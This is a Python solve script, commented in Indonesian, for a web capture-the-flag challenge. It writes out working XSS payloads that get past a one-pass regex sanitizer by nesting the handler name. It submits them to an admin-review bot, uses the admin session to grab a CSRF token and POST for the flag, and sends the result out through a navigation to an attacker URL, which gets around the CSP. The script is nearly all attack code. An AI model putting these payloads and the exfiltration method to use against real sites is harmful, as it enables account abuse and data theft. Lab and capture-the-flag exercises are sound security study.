#!/usr/bin/env python3
import sys
from urllib.parse import quote

try:
    import requests
except ImportError:
    requests = None


def build_probe(attacker):
    js = "location='" + attacker + "/?stage1=code-exec'"
    return '<img src=x oonerror=nerror="' + js + '">'


def build_exploit(attacker):
    js = (
        "fetch('/admin/dashboard',{credentials:'include'})"
        ".then(r=>r.text())"
        ".then(d=>{"
            "var c=d.match(/csrf=([a-f0-9]+)/)[1];"
            "fetch('/admin/flag',{method:'POST',credentials:'include',"
                "headers:{'content-type':'application/x-www-form-urlencoded'},"
                "body:'csrf='+c})"
            ".then(r=>r.text())"
            ".then(f=>{location='" + attacker + "/?f='+encodeURIComponent(f)});"
        "})"
    )
    return '<img src=x oonerror=nerror="' + js + '">'


def submit(target, payload):
    note_url = target + '/view?rule=' + quote(payload, safe='')
    print("    note URL : " + note_url[:100] + ("..." if len(note_url) > 100 else ""))
    if requests is None:
        print("    [!] modul `requests` tidak ada; tempel note URL manual di " + target + "/report")
        return None
    r = requests.post(target + '/report', data={'url': note_url}, timeout=15)
    line = "Admin will review" if "Admin will review" in r.text else r.text[:200]
    print("    server   : HTTP %s | %s" % (r.status_code, line.strip()))
    return r


def analysis():
    print("""
[ANALISIS]
1. /view menaruh parameter `rule` ke innerHTML lewat Trusted Types policy
   'notePolicy'. Policy men-decode entity dulu lalu menghapus: `<script`,
   `iframe`, `srcdoc`, `javascript:`, dan `on\\w+=` (sekali jalan, greedy).
2. Vektor <script>/handler biasa mati. Tapi karena `on\\w+=` dihapus SEKALI
   dan regexnya greedy, token bisa di-nest:
       oonerror=nerror="JS"  -->  (hapus 1x "onerror=")  -->  onerror="JS"
   => eksekusi JS di dalam <img onerror>.
3. Cookie admin `admin_session` = httpOnly -> tidak bisa dibaca JS. Tapi kode
   kita jalan di origin admin (bot), jadi fetch same-origin membawa cookie.
4. /admin/flag = POST + butuh `csrf`. Nilai `csrf` hanya ada di
   /admin/dashboard (khusus admin). Jadi: fetch dashboard -> ambil csrf ->
   POST /admin/flag -> flag.
5. CSP `connect-src 'self'` memblok kirim keluar via fetch/img. Satu-satunya
   kanal keluar = navigasi: location = ATTACKER + '?f=' + flag.
""")


def main():
    if len(sys.argv) < 3:
        print("usage : solve.py <TARGET_BASE_URL> <ATTACKER_URL> [probe|full]")
        print("target: base URL challenge, mis. http://localhost:8091")
        print("attacker: penampung publik, mis. https://webhook.site/<uuid>")
        sys.exit(1)

    target = sys.argv[1].rstrip('/')
    attacker = sys.argv[2].rstrip('/')
    mode = sys.argv[3] if len(sys.argv) > 3 else 'full'

    analysis()

    if mode == 'probe':
        print("[STAGE 1] Buktikan eksekusi kode (belum sentuh flag).")
        print("    payload  : " + build_probe(attacker))
        submit(target, build_probe(attacker))
        print("    -> cek ATTACKER, harus ada hit '/?stage1=code-exec'.")
        return

    print("[STAGE 2+3] Ambil flag (dashboard->csrf->/admin/flag) lalu exfil via navigasi.")
    print("    payload  : " + build_exploit(attacker))
    submit(target, build_exploit(attacker))
    print("    -> flag muncul di ATTACKER sebagai '/?f=ITFest26{...}'.")


if __name__ == '__main__':
    main()
